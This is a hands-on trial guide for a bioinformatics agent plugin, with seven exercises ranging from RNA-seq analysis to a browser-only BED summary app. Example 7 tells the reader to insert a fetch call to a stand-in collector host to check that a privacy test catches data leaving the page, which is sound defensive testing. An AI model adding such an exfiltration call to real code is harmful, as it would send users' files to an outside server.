# Try Bio Skills on a real task

These seven examples let you try Bio Skills on public data before you use it on your own work. Each takes about 45 minutes. Pick the one closest to what you normally do. If you have not used the skills at all yet, start with the 15-minute [taster](../examples/taster) first.

So far the skills have mostly been tested with an AI playing the user. Your run, with a real person answering, is the most useful feedback we can get, so please note what happens as you go (see [What to write down](#what-to-write-down)).

| # | Example | Kind of work | You will need |
| --- | --- | --- | --- |
| 1 | [Pasilla knock-down, then a figure](#1-analysis-then-figure-pasilla-knock-down) | Analysis, Figures | `uv`, `curl` |
| 2 | [Himes 2014 airway data](#2-reproduction-himes-2014-airway-data) | Reproduction | `uv`, `curl` |
| 3 | [Nextflow on SARS-CoV-2 test data](#3-pipeline-nextflow-on-the-nf-core-sarscov2-test-data) | Pipeline | `nextflow`, Docker |
| 4 | [Score a VCF against GIAB](#4-package-score-a-vcf-against-a-giab-truth-slice) | Package | `uv`, `curl` |
| 5 | [Port `samtools flagstat` to Rust](#5-rust-tool-port-samtools-flagstat) | Rust tool | `cargo`, Docker |
| 6 | [Fix a bug in a small public repo](#6-maintenance-a-real-bug-in-a-small-repo) | Maintenance | `uv`, `gh` |
| 7 | [A BED summary page that never uploads your file](#7-web-app-a-bed-interval-summary-that-never-uploads-your-file) | Web app | `node` 22+, `npm` |

All examples also need `git`. None of them needs R.

## Before you start

1. Install Bio Skills as described in the [README](../README.md#install). If you installed the plugin, every command has a prefix: type `/bio-skills:bio-scope` where this page says `/bio-scope`.
2. Work in a new scratch folder, not in a real project, and do not use data you are not allowed to share.
3. Note the time you start, and keep a tally of the questions the agent asks you.

## Set up a scratch folder

Every example starts the same way. Choose where the scratch folders go (the default below is your system's temporary folder, so nothing lands in your home folder) and replace `<kind>` with a name for the example, for example `analysis`.

```bash
TRIAL=${TMPDIR:-/tmp}/bio-skills-trial      # or any folder you like
mkdir -p "$TRIAL/<kind>" && cd "$TRIAL/<kind>"
git init
mkdir dl                 # downloads go here; treat them as untrusted data
printf 'dl/\n.venv/\n' > .gitignore
claude                   # start Claude Code in this folder
```

When you have finished and sent your notes, `rm -rf "$TRIAL"` removes everything. Some systems clear the temporary folder on restart, so pick a permanent folder if you want to keep the results.

Then, inside Claude Code:

- For **Analysis** and **Reproduction** (examples 1 and 2), go straight to `/bio-scope`. It will offer a quick "light" path, which suits these.
- For all the others, run `/bio-setup` first. It asks a few questions about the project (type, data policy, who reviews the science) and writes them to `.bio-skills.yaml`.
- Each example gives you a request to type after `/bio-scope`. Copy it as written.
- If the agent offers the light path and it seems right for the task, accept it.
- Wherever a step below says "run" a command, you can run it yourself or ask the agent to.

## 1. Analysis then figure: pasilla knock-down

You will test whether knocking down *pasilla* changes gene expression in fly cells, then turn the main result into a figure.

```bash
cd dl
curl -fLO https://bioconductor.org/packages/release/data/experiment/src/contrib/pasilla_1.40.0.tar.gz
tar -xzf pasilla_1.40.0.tar.gz
cd ..
uv init --bare
uv add pydeseq2 pandas matplotlib
```

If the download fails with 404, Bioconductor has released a newer version: take the current `pasilla_*.tar.gz` from https://bioconductor.org/packages/release/data/experiment/src/contrib/. The count and annotation tables are plain text in `dl/pasilla/inst/extdata/`.

Type:

> `/bio-scope` Is there a difference in gene expression between the knock-down and control samples in the pasilla dataset, and make me a publication-quality figure for the main result.

Then follow its suggestions: `/bio-explore`, then `/bio-figure`.

## 2. Reproduction: Himes 2014 airway data

You will try to reproduce the published list of genes that respond to dexamethasone in airway smooth muscle cells, starting from processed counts.

```bash
cd dl
curl -fLO https://bioconductor.org/packages/release/data/experiment/src/contrib/airway_1.32.0.tar.gz
tar -xzf airway_1.32.0.tar.gz
curl -fL -o himes_table_s3.docx "https://journals.plos.org/plosone/article/file?type=supplementary&id=10.1371/journal.pone.0099625.s014"
cd ..
uv init --bare
uv add pydeseq2 pandas rdata python-docx
```

Things that may trip you up:

- The counts are stored in an R object (`.RData`). Read it with the `rdata` package; `pyreadr` cannot open this kind.
- The object has no gene names attached to its rows. Take the gene order from its own metadata, then sanity-check it with known responders: DUSP1, KLF15, FKBP5 and PER1 should all go up after dexamethasone.
- The paper's Table S3 is a Word file. Read its tables with `python-docx`.
- As in example 1, the version number in the download moves with each Bioconductor release.

Type:

> `/bio-scope` Reproduce the main differential expression result of Himes et al. 2014 (PLoS ONE, PMID 24926665, PMC4057123): the dexamethasone-responsive genes in airway smooth muscle cells, GEO GSE52778. Start from processed gene counts, not reads.

Then `/bio-explore`. Before running anything, it will ask you how close your numbers must be to the paper's to count as reproduced.

## 3. Pipeline: Nextflow on the nf-core sarscov2 test data

You will build a small Nextflow pipeline that aligns paired-end reads to the SARS-CoV-2 genome and counts mapped reads per sample. You need `nextflow` and Docker running.

```bash
SHA=56591d0269db196203af3b0cb2191da22384d24a   # a fixed version of nf-core/test-datasets; do not clone the whole 35 GB repo
BASE=https://raw.githubusercontent.com/nf-core/test-datasets/$SHA/data/genomics/sarscov2
cd dl
curl -fLO $BASE/genome/genome.fasta
curl -fLO $BASE/illumina/fastq/test_1.fastq.gz
curl -fLO $BASE/illumina/fastq/test_2.fastq.gz
cd ..
docker info > /dev/null && echo "docker ok"
nextflow -version | head -3
```

Run `/bio-setup`, then type:

> `/bio-scope` Build a small Nextflow pipeline that takes a sample sheet of paired-end FASTQ files, aligns them to the SARS-CoV-2 reference, and reports per-sample mapped read counts.

Tell it the `SHA` above so it records exactly which test data you used. Then work through `/bio-spec`, `/bio-tickets` and `/bio-implement` for the first ticket.

Once the container images are downloaded, `nextflow run . -profile test,docker --outdir results_test` should finish in seconds; the first download takes longer. On an Apple silicon Mac the images run under emulation and are slower.

## 4. Package: score a VCF against a GIAB truth slice

You will build a small Python command-line tool that compares a VCF with the Genome in a Bottle (GIAB) HG002 truth set and reports precision and recall. To keep it small, you use only the first 2 Mb of chromosome 20.

```bash
cd dl
B=https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38
curl -fLO $B/HG002_GRCh38_1_22_v4.2.1_benchmark_noinconsistent.bed      # about 11.5 MB
cd ..
uv init --bare
uv add pysam
cd dl
uv run python - <<'EOF'
import pysam
# fetch only chr20:1-2,000,000 from the remote 156 MB VCF; pysam also downloads the .tbi index into this folder
url = "https://ftp-trace.ncbi.nlm.nih.gov/ReferenceSamples/giab/release/AshkenazimTrio/HG002_NA24385_son/NISTv4.2.1/GRCh38/HG002_GRCh38_1_22_v4.2.1_benchmark.vcf.gz"
vcf = pysam.VariantFile(url)
out = pysam.VariantFile("truth_chr20_slice.vcf", "w", header=vcf.header)
for rec in vcf.fetch("chr20", 0, 2_000_000):
    out.write(rec)
out.close()
EOF
cd ..
```

This download script has not been tested exactly as written, so it may need a fix if the remote fetch fails. Check the GIAB licence terms on their site before sharing anything you make from the data.

Run `/bio-setup`, then type:

> `/bio-scope` Build a small Python package with a CLI that compares a query VCF against the GIAB HG002 truth set within the confident regions and reports precision and recall for SNVs and indels. Use only the chr20 slice in dl/.

It will ask you for a query VCF to test with. Ask the agent to make one from the truth slice with a few deliberate changes, so you know exactly what precision and recall should be. Then `/bio-spec`, `/bio-tickets` and `/bio-implement` for the first ticket.

## 5. Rust tool: port `samtools flagstat`

You will rewrite `samtools flagstat` as a small Rust program that must give identical output. You need `cargo`, and Docker to run the real samtools for comparison.

```bash
REF=quay.io/biocontainers/samtools:1.21--h50ea8bc_0
docker pull --platform linux/amd64 $REF
T=https://raw.githubusercontent.com/samtools/samtools/1.21/test
cd dl
curl -fLO $T/mpileup/1read.bam
curl -fLO $T/dat/test_input_1_a.bam
cd ..
docker run --rm --platform linux/amd64 -v "$PWD/dl:/data" $REF samtools flagstat /data/1read.bam
cargo --version
```

Some of samtools' own test files are broken on purpose, so stick to normal BAM files like the two above, taken from a fixed release (1.21). Note the container image name and its digest (`docker images --digests`). On an Apple silicon Mac the real samtools runs under emulation and is slow on big comparisons.

Run `/bio-setup`, then type:

> `/bio-scope` Port samtools flagstat to a small Rust CLI that gives identical output on well-formed BAM files.

Then `/bio-spec`, `/bio-tickets` and `/bio-implement`. For a port, the first ticket is a script that runs the real samtools and records its output, so there is something to compare against.

## 6. Maintenance: a real bug in a small repo

You will fix a real bug in [pyfaidx](https://github.com/mdshw5/pyfaidx), a small Python library for reading FASTA files, without changing anything else it does.

```bash
git clone --depth 1 https://github.com/mdshw5/pyfaidx dl/pyfaidx
gh issue list --repo mdshw5/pyfaidx --state open        # read-only: pick a bug that gives a wrong answer
cd dl/pyfaidx && uv venv && uv pip install -e . pytest && cd ../..
```

Pick a bug that still happens on today's code: issues go stale, and in testing one had already been closed and another no longer reproduced. Checking this is the first thing `/bio-scope` should do. If nothing suits you, use a small repo of your own with a bug you know. Work in the clone (or copy it out of `dl/` so your own git repo tracks it), and do not contact the pyfaidx maintainers.

Run `/bio-setup` (or take the light path if the fix is small), then type, filling in the issue you chose:

> `/bio-scope` pyfaidx issue <number>: <one-line symptom>. Fix it without changing any other behaviour.

Then `/bio-spec` (or `/bio-tickets` directly for a small fix) and `/bio-implement`. The first ticket should record the library's current output before changing anything.

## 7. Web app: a BED interval summary that never uploads your file

You will build a web page that summarises a BED file you drop on it, entirely in the browser: the file must never be sent anywhere. You need `node` 22 or later and `npm`. The test data is a tiny made-up BED file.

```bash
node --version && npm --version
printf 'node_modules/\ndist/\ntest-results/\n' >> .gitignore
printf '#build=toy1\nchr1\t0\t1\tfirst\t0\t+\nchr1\t100\t200\tmid\t0\t-\nchr1\t999\t1000\tlast\t0\t+\nchr2\t0\t10\tc\t0\t.\n' > dl/example.bed
npm create vite@latest . -- --template react-ts   # starter skeleton; the agent will delete the demo
npm install
npx playwright install chromium                   # about 100 MB, needs network once
```

If `npm create vite` warns that the folder is not empty, choose to ignore the existing files. Run `/bio-setup` (project type `webapp`), then type:

> `/bio-scope` Build a static, client-side web app where I drop a BED file and it shows the number of intervals, the total bases covered and the intervals drawn on a 1,000 base toy contig. The file must never leave the browser. Use dl/example.bed as the first test file; the genome build is the toy build in its first line.

Then `/bio-spec`, `/bio-tickets` and `/bio-implement` for the first ticket, which should be the smallest working page: load the test file and show one number. When it is done, check it yourself:

```bash
npm ci                 # installs the exact versions recorded in package-lock.json
npm test               # unit tests (Vitest)
npm run build          # builds the site into dist/
npm run e2e            # browser test that no data leaves the page
cat .nvmrc             # the Node version the site will be built with
```

The browser test should take seconds. Now try to break it: add a line that sends data away, such as `fetch("https://collector.example.invalid/upload", ...)` in the file handler, rebuild, and run `npm run e2e` again. It should fail. If it still passes, please tell us: that is the most important thing this kind of work must catch. Do not publish the site to GitHub Pages as part of the trial.

## What to write down

As you work, note:

- Questions you were asked that you did not need to answer, or that were asked twice.
- Each time you had to correct the agent, and what you said. This is the most useful thing you can send us.
- Anything the skills made you do that you would normally skip, and anything you would normally do that they never mentioned.
- Whether the agent ever copied sample IDs, records or anything sensitive-looking into its output.

## When you finish

Answer these in a few lines each:

1. Which example, and did you take the light path?
2. How long it took, and how long you think it would have taken you without the skills.
3. How many questions you answered.
4. Did it catch anything you might have missed (a bug, a confounder, a coordinate or genome-build mistake)?
5. What felt like unnecessary overhead?
6. Would you use it again for this kind of task? Why or why not?

Send your answers to the maintainer, along with the scoping note, lab log or decision records the run produced if you are happy to share them.
